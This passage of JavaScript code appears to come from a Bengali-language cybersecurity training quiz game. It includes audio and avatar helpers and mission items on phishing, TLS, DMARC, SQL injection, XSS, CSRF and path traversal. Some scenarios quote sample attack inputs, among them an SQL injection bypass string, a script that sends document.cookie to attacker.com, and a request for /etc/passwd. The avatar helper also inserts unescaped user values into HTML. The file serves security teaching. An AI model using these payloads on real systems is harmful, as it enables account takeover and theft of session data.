// API Endpoint Configuration (Works both on standalone server and GitHub Pages)
const IS_STATIC_HOST = typeof window !== 'undefined' && window.location.hostname.includes('github.io');
const API_BASE = IS_STATIC_HOST ? 'https://sentinelx-defense.onrender.com' : '';

// ==========================================
// CYBERGAMES — SENTINELX MULTIPLAYER ARENA
// Level 1-4 Training Academy & Level 5 Live 1v1 Duels
// ==========================================

// ============ AUDIO SYNTHESIZER ============
class CyberSoundSynthesizer {
  constructor() {
    this.ctx = null;
    this.enabled = localStorage.getItem('cybergames_audio') !== 'false';
  }

  init() {
    if (!this.ctx && typeof AudioContext !== 'undefined') {
      const AudioCtx = window.AudioContext || window.webkitAudioContext;
      this.ctx = new AudioCtx();
    }
    if (this.ctx && this.ctx.state === 'suspended') {
      this.ctx.resume();
    }
  }

  playTone(freq, type = 'sine', duration = 0.1, gainVal = 0.08) {
    if (!this.enabled) return;
    try {
      this.init();
      if (!this.ctx) return;
      const osc = this.ctx.createOscillator();
      const gain = this.ctx.createGain();
      osc.type = type;
      osc.frequency.setValueAtTime(freq, this.ctx.currentTime);
      gain.gain.setValueAtTime(gainVal, this.ctx.currentTime);
      gain.gain.exponentialRampToValueAtTime(0.0001, this.ctx.currentTime + duration);
      osc.connect(gain);
      gain.connect(this.ctx.destination);
      osc.start();
      osc.stop(this.ctx.currentTime + duration);
    } catch (e) {}
  }

  click() {
    this.playTone(700, 'triangle', 0.05, 0.04);
  }

  correct() {
    if (!this.enabled) return;
    try {
      this.init();
      const now = this.ctx.currentTime;
      [440, 554.37, 659.25, 880].forEach((f, i) => {
        const osc = this.ctx.createOscillator();
        const gain = this.ctx.createGain();
        osc.type = 'sine';
        osc.frequency.setValueAtTime(f, now + i * 0.06);
        gain.gain.setValueAtTime(0.06, now + i * 0.06);
        gain.gain.exponentialRampToValueAtTime(0.0001, now + i * 0.06 + 0.18);
        osc.connect(gain);
        gain.connect(this.ctx.destination);
        osc.start(now + i * 0.06);
        osc.stop(now + i * 0.06 + 0.2);
      });
    } catch (e) {}
  }

  wrong() {
    if (!this.enabled) return;
    try {
      this.init();
      const now = this.ctx.currentTime;
      [180, 140].forEach((f, i) => {
        const osc = this.ctx.createOscillator();
        const gain = this.ctx.createGain();
        osc.type = 'sawtooth';
        osc.frequency.setValueAtTime(f, now + i * 0.1);
        gain.gain.setValueAtTime(0.08, now + i * 0.1);
        gain.gain.exponentialRampToValueAtTime(0.0001, now + i * 0.1 + 0.2);
        osc.connect(gain);
        gain.connect(this.ctx.destination);
        osc.start(now + i * 0.1);
        osc.stop(now + i * 0.1 + 0.22);
      });
    } catch (e) {}
  }

  laserShoot() {
    if (!this.enabled) return;
    try {
      this.init();
      const now = this.ctx.currentTime;
      const osc = this.ctx.createOscillator();
      const gain = this.ctx.createGain();
      osc.type = 'sawtooth';
      osc.frequency.setValueAtTime(900, now);
      osc.frequency.exponentialRampToValueAtTime(100, now + 0.25);
      gain.gain.setValueAtTime(0.12, now);
      gain.gain.exponentialRampToValueAtTime(0.001, now + 0.25);
      osc.connect(gain);
      gain.connect(this.ctx.destination);
      osc.start(now);
      osc.stop(now + 0.26);
    } catch (e) {}
  }

  shieldHit() {
    if (!this.enabled) return;
    try {
      this.init();
      const now = this.ctx.currentTime;
      const osc = this.ctx.createOscillator();
      const gain = this.ctx.createGain();
      osc.type = 'square';
      osc.frequency.setValueAtTime(120, now);
      gain.gain.setValueAtTime(0.15, now);
      gain.gain.exponentialRampToValueAtTime(0.001, now + 0.3);
      osc.connect(gain);
      gain.connect(this.ctx.destination);
      osc.start(now);
      osc.stop(now + 0.32);
    } catch (e) {}
  }

  keystroke() {
    if (!this.enabled) return;
    try {
      this.init();
      const now = this.ctx.currentTime;
      const osc = this.ctx.createOscillator();
      const gain = this.ctx.createGain();
      osc.type = 'sine';
      osc.frequency.setValueAtTime(1200 + Math.random() * 400, now);
      gain.gain.setValueAtTime(0.02, now);
      gain.gain.exponentialRampToValueAtTime(0.0001, now + 0.04);
      osc.connect(gain);
      gain.connect(this.ctx.destination);
      osc.start(now);
      osc.stop(now + 0.045);
    } catch (e) {}
  }

  siren() {
    if (!this.enabled) return;
    try {
      this.init();
      const now = this.ctx.currentTime;
      const osc = this.ctx.createOscillator();
      const gain = this.ctx.createGain();
      osc.type = 'sawtooth';
      osc.frequency.setValueAtTime(600, now);
      osc.frequency.linearRampToValueAtTime(1050, now + 0.2);
      osc.frequency.linearRampToValueAtTime(600, now + 0.4);
      gain.gain.setValueAtTime(0.07, now);
      gain.gain.exponentialRampToValueAtTime(0.0001, now + 0.42);
      osc.connect(gain);
      gain.connect(this.ctx.destination);
      osc.start(now);
      osc.stop(now + 0.43);
    } catch (e) {}
  }

  victory() {
    if (!this.enabled) return;
    try {
      this.init();
      const now = this.ctx.currentTime;
      const notes = [523.25, 659.25, 783.99, 1046.50, 1318.51];
      notes.forEach((f, i) => {
        const osc = this.ctx.createOscillator();
        const gain = this.ctx.createGain();
        osc.type = 'triangle';
        osc.frequency.setValueAtTime(f, now + i * 0.1);
        gain.gain.setValueAtTime(0.09, now + i * 0.1);
        gain.gain.exponentialRampToValueAtTime(0.0001, now + i * 0.1 + 0.35);
        osc.connect(gain);
        gain.connect(this.ctx.destination);
        osc.start(now + i * 0.1);
        osc.stop(now + i * 0.1 + 0.4);
      });
    } catch (e) {}
  }
}

const sounds = new CyberSoundSynthesizer();

function toggleAudio() {
  sounds.enabled = !sounds.enabled;
  localStorage.setItem('cybergames_audio', sounds.enabled ? 'true' : 'false');
  document.getElementById('soundIcon').textContent = sounds.enabled ? '🔊' : '🔇';
  if (sounds.enabled) sounds.click();
}

function haptic(type = 'light') {
  if (typeof navigator !== 'undefined' && navigator.vibrate) {
    if (type === 'light') navigator.vibrate(30);
    else if (type === 'hit') navigator.vibrate([60, 40, 90]);
    else if (type === 'win') navigator.vibrate([100, 50, 150]);
  }
}

function triggerConfetti() {
  if (typeof confetti === 'function') {
    confetti({
      particleCount: 80,
      spread: 70,
      origin: { y: 0.6 },
      colors: ['#06b6d4', '#10b981', '#ec4899', '#f59e0b']
    });
  }
}

// ============ AVATAR & GENDER HELPERS ============
function renderAvatarHTML(avatar, sizeClass = "w-full h-full") {
  if (!avatar) return '<span class="flex items-center justify-center">🔰</span>';
  if (avatar.startsWith('data:image') || avatar.startsWith('http')) {
    return `<img src="${avatar}" class="${sizeClass} object-cover rounded-full" alt="Avatar">`;
  }
  return `<span class="flex items-center justify-center">${avatar}</span>`;
}

function renderGenderBadge(gender) {
  if (gender === 'female') {
    return `<span class="text-[9px] font-bold px-1.5 py-0.2 rounded-full bg-pink-500/20 text-pink-300 border border-pink-500/40">♀️ Female</span>`;
  }
  return `<span class="text-[9px] font-bold px-1.5 py-0.2 rounded-full bg-cyan-500/20 text-cyan-300 border border-cyan-500/40">♂️ Male</span>`;
}

// Client-side image compression: crops and resizes to 128x128 JPEG at 0.8 quality
function compressImage(file, maxSize = 128) {
  return new Promise((resolve, reject) => {
    if (!file || !file.type.startsWith('image/')) {
      return reject(new Error('Please select a valid image file.'));
    }
    const reader = new FileReader();
    reader.onerror = reject;
    reader.onload = (e) => {
      const img = new Image();
      img.onerror = reject;
      img.onload = () => {
        const canvas = document.createElement('canvas');
        canvas.width = maxSize;
        canvas.height = maxSize;
        const ctx = canvas.getContext('2d');

        // Center square crop
        const minDim = Math.min(img.width, img.height);
        const sx = (img.width - minDim) / 2;
        const sy = (img.height - minDim) / 2;

        ctx.drawImage(img, sx, sy, minDim, minDim, 0, 0, maxSize, maxSize);
        const dataUrl = canvas.toDataURL('image/jpeg', 0.82);
        resolve(dataUrl);
      };
      img.src = e.target.result;
    };
    reader.readAsDataURL(file);
  });
}

const TRAINING_MISSIONS = [
  // LEVEL 1: NOVICE HACKER DEFENSE
  {
    id: "l1m1", level: 1, levelName: "LEVEL 1: NOVICE DEFENSE", icon: "🔑", title: "পাসওয়ার্ড ও হ্যাশিং শক্তি",
    subtitle: "Password Cryptography", xp: 25, difficulty: "EASY", category: "Auth Security",
    scenario: "> SYSTEM ALERT: ডিকশনারি ব্রুটফোর্সে ৫ সেকেন্ডে পাসওয়ার্ড ক্র্যাক হয়েছে।\n> দুর্বল পাসওয়ার্ড: 'Dhaka@2024'\n> মিশন: হাই-এন্ট্রপি সিকিউর পাসওয়ার্ড চিহ্নিত করুন।",
    question: "নিচের কোন পাসওয়ার্ডটি আধুনিক জিপিউ ব্রুটফোর্স অ্যাটাকের বিরুদ্ধে সবচেয়ে বেশি সুরক্ষিত?",
    answers: ["Password@1234", "sylhet_bangladesh", "X#9qL!2026*mK#v9", "1234567890"],
    correct: 2,
    hint: "কমপক্ষে ১২+ ক্যারেক্টার এবং নন-ডিকশনারি ক্যাপিটাল, স্মল, স্পেশাল চিহ্ন ও ডিজিটের মিশ্রণ খুঁজুন।",
    debrief: "X#9qL!2026*mK#v9 পাসওয়ার্ডটির এন্ট্রপি ৮৫+ বিটস। ডিকশনারি বা কমন রেইনবো টেবিলে এর কোনো উপস্থিতি নেই।",
    realWorld: "২০২৩ সালে ৮০% এর বেশি অ্যাকাউন্ট কম্প্রোমাইজ হয়েছে দুর্বল বা বারবার ব্যবহৃত পাসওয়ার্ডের কারণে।"
  },
  {
    id: "l1m2", level: 1, levelName: "LEVEL 1: NOVICE DEFENSE", icon: "🎣", title: "স্পিয়ার ফিশিং ও ফেক লিঙ্ক",
    subtitle: "Phishing Identification", xp: 25, difficulty: "EASY", category: "Social Defense",
    scenario: "> INCOMING EMAIL:\n> From: verify@account-bkash-security.org\n> Subject: জরুরি: আপনার পিন রিসেট করুন নতুবা অ্যাকাউন্ট স্থগিত হবে!\n> Link: http://bit.ly/secure-bkash-login",
    question: "এই ইমেইলটির সবচেয়ে বড় ফিশিং রেড-ফ্ল্যাগ (Red Flag) কোনটি?",
    answers: [
      "ইমেইলে জরুরি লেখা আছে",
      "অফিসিয়াল ডোমেইন (bkash.com) নয় এবং শর্ট-লিঙ্ক ব্যবহার করে আসল ঠিকানা গোপন করা হয়েছে",
      "ইমেইলটি বাংলায় পাঠানো হয়েছে",
      "কোনো এটাচমেন্ট ফাইল নেই"
    ],
    correct: 1,
    hint: "যেকোনো ইমেইলে সর্বপ্রথম প্রেরকের অফিসিয়াল ডোমেইন নেম চেক করতে হয়।",
    debrief: "আসল প্রতিষ্ঠান কখনোই .org বা শর্ট-লিঙ্কে লগইন করায় না। সবসময় ব্রাউজারে আসল বুকমার্ক বা অফিশিয়াল অ্যাপ ব্যবহার করা উচিত।",
    realWorld: "বাংলাদেশে মোবাইল ব্যাংকিং ফিশিংয়ে প্রতি মাসে শত শত মানুষ প্রতারিত হয় সচেতনতার অভাবে।"
  },
  {
    id: "l1m3", level: 1, levelName: "LEVEL 1: NOVICE DEFENSE", icon: "🔒", title: "HTTPS ও TLS এনক্রিপশন",
    subtitle: "In-Transit Cryptography", xp: 30, difficulty: "EASY", category: "Cryptography",
    scenario: "> NETWORK SNIFFER CAPTURE:\n> Unencrypted HTTP Traffic: GET /login?user=admin&pass=Secret123\n> Attacker on public WiFi reading plaintext!",
    question: "HTTP-র বদলে HTTPS চালু থাকলে হ্যাকার ওয়াইফাই দিয়ে ডেটা পড়তে পারে না কেন?",
    answers: [
      "HTTPS পেজটি দ্রুত লোড হয়",
      "TLS ক্রিপ্টোগ্রাফিক হ্যান্ডশেক সমস্ত ট্র্যাফিককে এনক্রিপ্ট করে স্ক্র্যাম্বলড সাইফারটেক্সটে পরিণত করে",
      "HTTPS শুধুমাত্র দিনে কাজ করে",
      "HTTPS সব ফাইল ডিলিট করে দেয়"
    ],
    correct: 1,
    hint: "TLS ক্লায়েন্ট ও ওয়েব সার্ভারের মাঝে এন্ড-টু-এন্ড এনক্রিপ্টেড টানেল গঠন করে।",
    debrief: "TLS 1.3 এ সিমেট্রিক AES-GCM দিয়ে ডেটা এনক্রিপ্ট থাকে। ফলে পাবলিক ওয়াইফাইয়ের যেকোনো স্নিফার কেবল অর্থহীন বাইনারি দেখে।",
    realWorld: "SentinelX ডিফেন্স স্ক্যানার প্রতিটি সাইটের এসএসএল/টিএলএস গ্রেড অডিট করে দুর্বল সাইফার ব্লক করে।"
  },
  {
    id: "l1m4", level: 1, levelName: "LEVEL 1: NOVICE DEFENSE", icon: "📱", title: "2FA ও ডায়নামিক TOTP",
    subtitle: "Two-Factor Defense", xp: 30, difficulty: "EASY", category: "Auth Security",
    scenario: "> ADVERSARY BREACH: হ্যাকার ইউজারের পাসওয়ার্ড চুরি করেছে কিন্তু অ্যাকাউন্টে ঢুকতে পারছে না!",
    question: "পাসওয়ার্ড চুরি হওয়া সত্ত্বেও 2FA কীভাবে অ্যাকাউন্টটিকে রক্ষা করে?",
    answers: [
      "হ্যাকার পাসওয়ার্ড ভুলে যায়",
      "লগইনের জন্য পাসওয়ার্ড ছাড়াও ইউজারের ফোনে থাকা প্রতি ৩০ সেকেন্ডে পরিবর্তিত সিক্রেট ওটিপি কোড প্রয়োজন হয়",
      "2FA ইন্টারনেট বন্ধ করে দেয়",
      "অ্যাকাউন্ট নিজে নিজেই ডিলিট হয়ে যায়"
    ],
    correct: 1,
    hint: "Something you know (Password) + Something you have (Phone / Authenticator).",
    debrief: "Google Authenticator বা TOTP কোড টাইম-বেসড ওয়ান টাইম পাসওয়ার্ড জেনারেট করে। পাসওয়ার্ড লিক হলেও সেকেন্ড ফ্যাক্টর ছাড়া হ্যাকার ব্যর্থ হয়।",
    realWorld: "মাইক্রোসফটের ডাটা অনুযায়ী, 2FA চালু থাকলে ৯৯.৯% ক্রেডেনশিয়াল স্টাফিং অ্যাটাক ব্যর্থ হয়।"
  },
  {
    id: "l1m5", level: 1, levelName: "LEVEL 1: NOVICE DEFENSE", icon: "📶", title: "পাবলিক ওয়াইফাই ইভিল টুইন",
    subtitle: "Rogue AP Neutralization", xp: 35, difficulty: "EASY", category: "Network",
    scenario: "> AIRPORT CAFE: হ্যাকার একটি ভুয়া ওয়াইফাই হটস্পট খুলেছে যার নাম হুবহু 'Airport_Free_Wifi'!",
    question: "পাবলিক ওয়াইফাইতে ম্যান-ইন-দ্য-মিডল (MITM) স্নিফিং থেকে নিরাপদ থাকার সবচেয়ে কার্যকর উপায় কোনটি?",
    answers: [
      "ইনকগনিটো মোড অন করা",
      "একটি ট্রাস্টেড এনক্রিপ্টেড VPN টানেল ব্যবহার করা এবং সেনসিটিভ ট্রানজেকশন এড়িয়ে চলা",
      "ব্রাউজার হিস্ট্রি মুছে ফেলা",
      "স্ক্রিন অফ করে রাখা"
    ],
    correct: 1,
    hint: "VPN আপনার সমস্ত ট্র্যাফিককে একটি মিলিটারি-গ্রেড এনক্রিপ্টেড টানেলে মুড়িয়ে পাবলিক রাউটারকে বাইপাস করে।",
    debrief: "পাবলিক ওয়াইফাইতে পাশের যেকোনো হ্যাকার এআরপি পয়জনিং করতে পারে। ভিপিএন চালু থাকলে আক্রমণকারী কেবল এনক্রিপ্টেড টানেল দেখে।",
    realWorld: "আন্তর্জাতিক বিমানবন্দরে সাইবার ক্রিমিনালরা প্রায়ই রোগ এপি বসিয়ে ভ্রমণকারীদের তথ্য চুরি করে।"
  },

  // LEVEL 2: NETWORK RECONNAISSANCE
  {
    id: "l2m1", level: 2, levelName: "LEVEL 2: NETWORK RECON", icon: "🚪", title: "পোর্ট স্ক্যানিং ও এক্সপোজড সার্ভিস",
    subtitle: "Nmap Surface Analysis", xp: 40, difficulty: "MEDIUM", category: "Recon",
    scenario: "> NMAP RECON:\n> 22/tcp   open  SSH\n> 80/tcp   open  HTTP\n> 3306/tcp open  MySQL\n> 3389/tcp open  RDP",
    question: "একটি প্রোডাকশন সার্ভারের এক্সটার্নাল আইপিতে 3306 (MySQL) ওপেন থাকা কেন মারাত্মক ঝুঁকি?",
    answers: [
      "সাইট স্লো হবে",
      "ইন্টারনেট থেকে সরাসরি ডাটাবেজে ব্রুটফোর্স আক্রমণ চালিয়ে ডাটা লিক বা ড্রপ করা সম্ভব",
      "পিসির ফ্যান জোরে ঘুরবে",
      "গুগলে র‍্যাংক কমবে"
    ],
    correct: 1,
    hint: "ডাটাবেজ পোর্ট কখনো পাবলিক ইন্টারনেটে লিসেন করা উচিত নয়, কেবল লোকালহোস্ট বা প্রাইভেট ভিপিসিতে থাকা উচিত।",
    debrief: "ডাটাবেজ পোর্ট পাবলিক থাকলে অটোমেটেড বট কয়েক মিনিটের মধ্যে ডিফল্ট পাসওয়ার্ড ব্রুটফোর্স করে সার্ভার হাইজ্যাক করে।",
    realWorld: "SentinelX Attack Surface Reconnaissance স্বয়ংক্রিয়ভাবে পোর্ট 3306, 27017, 3389 এক্সপোজার ধরা মাত্র অ্যালার্ট দেয়।"
  },
  {
    id: "l2m2", level: 2, levelName: "LEVEL 2: NETWORK RECON", icon: "📬", title: "ইমেইল স্পুফিং (SPF ও DMARC)",
    subtitle: "Brand Spoofing Defense", xp: 45, difficulty: "MEDIUM", category: "Email Defense",
    scenario: "> DNS RECORDS:\n> target.com TXT -> 'v=spf1 include:_spf.google.com ~all'\n> _dmarc.target.com TXT -> 'v=DMARC1; p=none;'",
    question: "DMARC পলিসিতে 'p=none' থাকলে হ্যাকার কী সুযোগ পায়?",
    answers: [
      "ইমেইল সার্ভার বন্ধ হয়",
      "হ্যাকার প্রতিষ্ঠানের নামে (যেমন ceo@target.com) ভুয়া ফিশিং মেইল পাঠালেও রিসিভার মেইলবক্স তা ব্লক করে না",
      "ইমেইল ফন্ট বদলে যায়",
      "পাসওয়ার্ড লিক হয়"
    ],
    correct: 1,
    hint: "p=none মানে কেবল পর্যবেক্ষণ। স্পুফিং ঠেকাতে 'p=reject' বাধ্যতামূলক।",
    debrief: "DMARC p=none স্পুফ করা মেইল ড্রপ করে না। কাস্টমারদের ভুয়া ইনভয়েস পাঠিয়ে কোটি টাকার ফ্রড করা সম্ভব হয়।",
    realWorld: "আমরা দেখেছি শীর্ষস্থানীয় একাধিক বাংলাদেশি ই-কমার্স সাইটে এখনো এই p=none দুর্বলতা রয়েছে।"
  },
  {
    id: "l2m3", level: 2, levelName: "LEVEL 2: NETWORK RECON", icon: "🌐", title: "DNSSEC ও ক্যাশ পয়জনিং",
    subtitle: "DNS Tamper Proofing", xp: 45, difficulty: "MEDIUM", category: "Network",
    scenario: "> POISONED DNS: হ্যাকার লোকাল ক্যাশে ভুয়া আইপি ঢুকিয়ে দিয়েছে। ব্যবহারকারী ব্যাংকের আসল ঠিকানায় গিয়েও ফেক সার্ভারে যাচ্ছে!",
    question: "ডিএনএস স্পুফিং ও ক্যাশ পয়জনিং পুরোপুরি বন্ধ করতে কোন সিকিউরিটি মেকানিজম বিশ্বজুড়ে ব্যবহৃত হয়?",
    answers: [
      "রাউটার রিস্টার্ট করা",
      "DNSSEC (DNS Security Extensions) ক্রিপ্টোগ্রাফিক ডিজিটাল সিগনেচার ভ্যালিডেশন",
      "সাইট বুকমার্ক করা",
      "উইন্ডোজ রিফ্রেশ করা"
    ],
    correct: 1,
    hint: "DNSSEC ডিএনএস রেকর্ডে ক্রিপ্টোগ্রাফিক ডিজিটাল সিগনেচার যুক্ত করে তথ্যের সত্যতা নিশ্চিত করে।",
    debrief: "DNSSEC পাবলিক-কী ক্রিপ্টোগ্রাফির মাধ্যমে নিশ্চিত করে যে ডিএনএস রিসপন্সটি আসল অথরিটেটিভ সার্ভার থেকেই এসেছে।",
    realWorld: "বিশ্বের অধিকাংশ সেন্ট্রাল ব্যাংক তাদের মূল ডোমেইনে বাধ্যতামূলক DNSSEC প্রয়োগ করে।"
  },
  {
    id: "l2m4", level: 2, levelName: "LEVEL 2: NETWORK RECON", icon: "🗺️", title: "সাবডোমেইন লিক ও শেডো আইটি",
    subtitle: "Attack Surface Discovery", xp: 50, difficulty: "MEDIUM", category: "Recon",
    scenario: "> SUBDOMAIN RECON:\n> - staging.company.com (Debug mode on)\n> - dev-api.company.com (API docs open)\n> - old.company.com (Unpatched server)",
    question: "ডেভেলপারদের ফেলে রাখা 'staging' বা 'test' সাবডোমেইন কেন হ্যাকারদের প্রধান আক্রমণের পথ হয়?",
    answers: [
      "সাবডোমেইন বেশি র‍্যাম খায়",
      "এগুলোতে প্রোডাকশনের মতো কড়া ফায়ারওয়াল বা প্যাচ থাকে না এবং ডেভেলপাররা টেস্ট এপিআই কী ও ডিবাগ মোড ওপেন রেখে ফেলে",
      "সাবডোমেইন সার্চে আসে না",
      "এগুলোতে কোনো ডাটাবেজ থাকে না"
    ],
    correct: 1,
    hint: "ভুলে ফেলে রাখা পুরনো সাবডোমেইনে আন-প্যাচড লাইব্রেরি ও ডিবাগিং তথ্য এক্সপোজড থাকে।",
    debrief: "বহু নামকরা প্রতিষ্ঠানের মূল সাইট সুরক্ষিত হলেও স্ট্যাগিং সাবডোমেইনে অ্যাডমিন পাসওয়ার্ড ও এপিআই কী লিক থাকায় পুরো নেটওয়ার্ক কম্প্রোমাইজ হয়।",
    realWorld: "SentinelX Attack Surface Reconnaissance স্বয়ংক্রিয়ভাবে সাবডোমেইন এনিউমারেশন করে ঝুঁকিপূর্ণ এন্ডপয়েন্ট সনাক্ত করে।"
  },
  {
    id: "l2m5", level: 2, levelName: "LEVEL 2: NETWORK RECON", icon: "🧱", title: "ফায়ারওয়াল প্রিন্সিপাল (Default Deny)",
    subtitle: "Perimeter Ingress Hardening", xp: 50, difficulty: "MEDIUM", category: "Perimeter",
    scenario: "> CLOUD AUDIT: ক্লাউড সিকিউরিটি গ্রুপে ইনবাউন্ড রুল দেখাচ্ছে: '0.0.0.0/0 ALL PORTS ALLOWED'.",
    question: "এই কনফিগারেশন ত্রুটি দূর করার জন্য আদর্শ ডিফেন্স প্রিন্সিপাল কোনটি?",
    answers: [
      "পোর্টগুলোর নাম পরিবর্তন করা",
      "Principle of Least Privilege & Default Deny — শুধুমাত্র প্রয়োজনীয় পোর্ট (80, 443) এলাউ করা এবং অভ্যন্তরীণ সার্ভিস ভিপিসিতে রাখা",
      "সার্ভার স্পিড বাড়ানো",
      "ফায়ারওয়াল বন্ধ করে দেওয়া"
    ],
    correct: 1,
    hint: "প্রয়োজনীয় সর্বনিম্ন এক্সেস এলাউ করা এবং বাকি সব ডিফল্ট ব্লক (Default Deny) রাখা।",
    debrief: "ডিফল্ট ডিনাই আর্কিটেকচার অনুযায়ী সার্ভারে কেবল স্পেসিফিক পোর্ট অনুমোদিত থাকবে, আর ইন্টারনাল ম্যানেজমেন্ট কেবল ভিপিএন দিয়ে নিয়ন্ত্রিত হবে।",
    realWorld: "ক্লাউড ডাটা লিকের অন্যতম প্রধান কারণ হলো মিসকনফিগার করা ফায়ারওয়াল রুলস।"
  },

  // LEVEL 3: WEB APPLICATION EXPLOITS
  {
    id: "l3m1", level: 3, levelName: "LEVEL 3: WEB EXPLOITS", icon: "💉", title: "এসকিউএল ইনজেকশন (SQLi)",
    subtitle: "Database Attack Prevention", xp: 60, difficulty: "HARD", category: "Web Exploitation",
    scenario: "> VULNERABLE LOGIN QUERY:\n> SELECT * FROM users WHERE user = '$USER_INPUT' AND pass = '$PASS_INPUT'\n> Attacker Input: ' OR '1'='1' --",
    question: "' OR '1'='1' -- ইনপুট দিলে কেন পাসওয়ার্ড ছাড়াই অ্যাডমিন অ্যাকাউন্টে লগইন হয়ে যায়?",
    answers: [
      "ডাটাবেজ পাসওয়ার্ড পরিবর্তন করে ফেলে",
      "ইনপুটটি এসকিউএল লজিককে অলওয়েজ ট্রু (Always True) বানিয়ে দেয় এবং বাকি কুয়েরি কমেন্ট আউট করে বাইপাস করে",
      "সার্ভার ক্র্যাশ করে",
      "ব্রাউজার কুকি মুছে ফেলে"
    ],
    correct: 1,
    hint: "১ সমান ১ সব সময় সত্য, ফলে হোয়্যার ক্লজের শর্ত সত্য ধরে পুরো প্রথম রেকর্ড (অ্যাডমিন) রিটার্ন করে।",
    debrief: "SQLi দূর করার একমাত্র টেকনিক্যাল উপায় হলো 'Parameterized Queries' বা 'Prepared Statements' ব্যবহার করা, যাতে ইউজার ইনপুট কোড হিসেবে রান না হয়।",
    realWorld: "২০২৩ সালের মুভইট (MOVEit) ট্রান্সফার ব্রিচে এসকিউএল ইনজেকশনের মাধ্যমে হাজার কোটি টাকার কর্পোরেট ডেটা চুরি হয়েছিল।"
  },
  {
    id: "l3m2", level: 3, levelName: "LEVEL 3: WEB EXPLOITS", icon: "👾", title: "ক্রস-সাইট স্ক্রিপ্টিং (XSS)",
    subtitle: "Client-Side Script Hijacking", xp: 65, difficulty: "HARD", category: "Web Exploitation",
    scenario: "> COMMENT PAYLOAD:\n> <script>fetch('http://attacker.com/steal?c='+document.cookie)</script>",
    question: "XSS আক্রমণ থেকে ব্রাউজার ও ইউজার কুকি রক্ষা করার জন্য কোন সিকিউরিটি মেকানিজম জরুরি?",
    answers: [
      "উইন্ডোজ অ্যান্টিভাইরাস",
      "Content Security Policy (CSP) হেডার এবং কুকিতে 'HttpOnly' ও 'Secure' ফ্ল্যাগ প্রয়োগ করা",
      "ওয়েবসাইটের ফন্ট ছোট করা",
      "জাভাস্ক্রিপ্ট কোড রিফ্রেশ করা"
    ],
    correct: 1,
    hint: "HttpOnly ফ্ল্যাগ থাকলে জাভাস্ক্রিপ্ট document.cookie পড়তে পারে না।",
    debrief: "Content Security Policy (CSP) আন-অথোরাইজড থার্ড-পার্টি স্ক্রিপ্ট এক্সিকিউশন আটকে দেয়, আর HttpOnly কুকি চুরি প্রতিহত করে।",
    realWorld: "SentinelX অডিট ইঞ্জিনে যে কোনো সাইটের CSP এবং কুকি ফ্ল্যাগ তাৎক্ষণিক টেস্ট করা হয়।"
  },
  {
    id: "l3m3", level: 3, levelName: "LEVEL 3: WEB EXPLOITS", icon: "🎭", title: "ক্রস-সাইট রিকোয়েস্ট ফোরজারি (CSRF)",
    subtitle: "Session State Manipulation", xp: 70, difficulty: "HARD", category: "Web Exploitation",
    scenario: "> ATTACK SIMULATION: ইউজার ব্যাংকিং সাইটে লগইন থাকা অবস্থায় ক্ষতিকর লিঙ্কে ক্লিক করল। হিডেন ফর্ম থেকে স্বয়ংক্রিয়ভাবে ফান্ড ট্রান্সফার রিকোয়েস্ট চলে গেল!",
    question: "এই CSRF আক্রমণ ব্যর্থ করে দিতে সার্ভার ডেভেলপারকে কী বাস্তবায়ন করতে হবে?",
    answers: [
      "শুধু পাসওয়ার্ড বড় করা",
      "প্রতিটি স্টেট-চেঞ্জিং ফর্ম ও রিকোয়েস্টে ক্রিপ্টোগ্রাফিক নন-প্রেডিক্টেবল 'Anti-CSRF Token' ভ্যালিডেশন এবং SameSite=Strict কুকি",
      "সার্ভার আইপি গোপন রাখা",
      "ক্যাপচা তুলে দেওয়া"
    ],
    correct: 1,
    hint: "অ্যান্টি-সিএসআরএফ টোকেন এমন একটি গোপন মান যা থার্ড-পার্টি সাইট জানতে পারে না।",
    debrief: "CSRF টোকেন ছাড়া সার্ভার কোনো পোস্ট রিকোয়েস্ট প্রসেস করবে না। ফলে অন্য সাইট থেকে অটো-সাবমিট করলেও টোকেন না থাকায় ব্লক হয়ে যাবে।",
    realWorld: "আধুনিক ওয়েব ফ্রেমওয়ার্ক (Laravel, Django, Express-csurf) ডিফল্টভাবেই CSRF প্রোটেকশন অফার করে।"
  },
  {
    id: "l3m4", level: 3, levelName: "LEVEL 3: WEB EXPLOITS", icon: "🖼️", title: "ক্লিকজ্যাকিং ও ইউআই রিড্রেসিং",
    subtitle: "X-Frame-Options Defense", xp: 70, difficulty: "HARD", category: "App Defense",
    scenario: "> ATTACK SETUP: হ্যাকার একটি ক্ষতিকর পেইজের পেছনে ট্রান্সপারেন্ট আইফ্রেমে ব্যাংকিং পেজ লোড করে ভিকটিমকে 'ফ্রি উপহার' বাটনে ক্লিক করাল!",
    question: "কোন রেসপন্স হেডার ব্যবহার করলে একটি ওয়েবসাইট অন্য কোনো সাইটের আইফ্রেমে লোড হওয়া পুরোপুরি নিষিদ্ধ করা যায়?",
    answers: [
      "Server: Apache",
      "X-Frame-Options: DENY (অথবা Content-Security-Policy: frame-ancestors 'none')",
      "Cache-Control: no-cache",
      "Access-Control-Allow-Origin: *"
    ],
    correct: 1,
    hint: "X-Frame-Options ব্রাউজারকে নির্দেশ দেয় পেজটি আইফ্রেমে রেন্ডার হবে কি না।",
    debrief: "X-Frame-Options: DENY না থাকলে ক্লিকজ্যাকিংয়ের মাধ্যমে ব্যবহারকারীর অজান্তেই সোশ্যাল লাইক, বাটন ক্লিক বা ফান্ড ট্রান্সফার করানো যায়।",
    realWorld: "SentinelX স্ক্যান রিপোর্টে ক্লিকজ্যাকিং অনুপস্থিত থাকলে সাথে সাথেই হাই-রিস্ক হিসেবে চিহ্নিত করা হয়।"
  },
  {
    id: "l3m5", level: 3, levelName: "LEVEL 3: WEB EXPLOITS", icon: "📁", title: "পাথ ট্রাভার্সাল (Directory Traversal)",
    subtitle: "Sensitive File Leakage", xp: 75, difficulty: "HARD", category: "Web Exploitation",
    scenario: "> INJECTED REQUEST:\n> GET /download.php?file=../../../../../../etc/passwd\n> Response: root:x:0:0:root:/root:/bin/bash...",
    question: "পাথ ট্রাভার্সাল দুর্বলতা স্থায়ীভাবে নির্মূল করার সর্বোত্তম কোডিং পদ্ধতি কোনটি?",
    answers: [
      "ফাইলের সাইজ ছোট করা",
      "সরাসরি ফাইলপাথ ইনপুটে না নিয়ে স্ট্রং হোয়াইটলিস্ট (ID to File mapping) ও পাথ নরমালাইজেশন চেক করা",
      "সব ফাইল ডিলিট করে দেওয়া",
      "লগইন পাসওয়ার্ড বদলে ফেলা"
    ],
    correct: 1,
    hint: "ইউজারের ইনপুট করা '../' সরাসরি ফাইল সিস্টেমে পাস না করে সার্ভার-সাইড আইডি ম্যাপিং ব্যবহার করুন।",
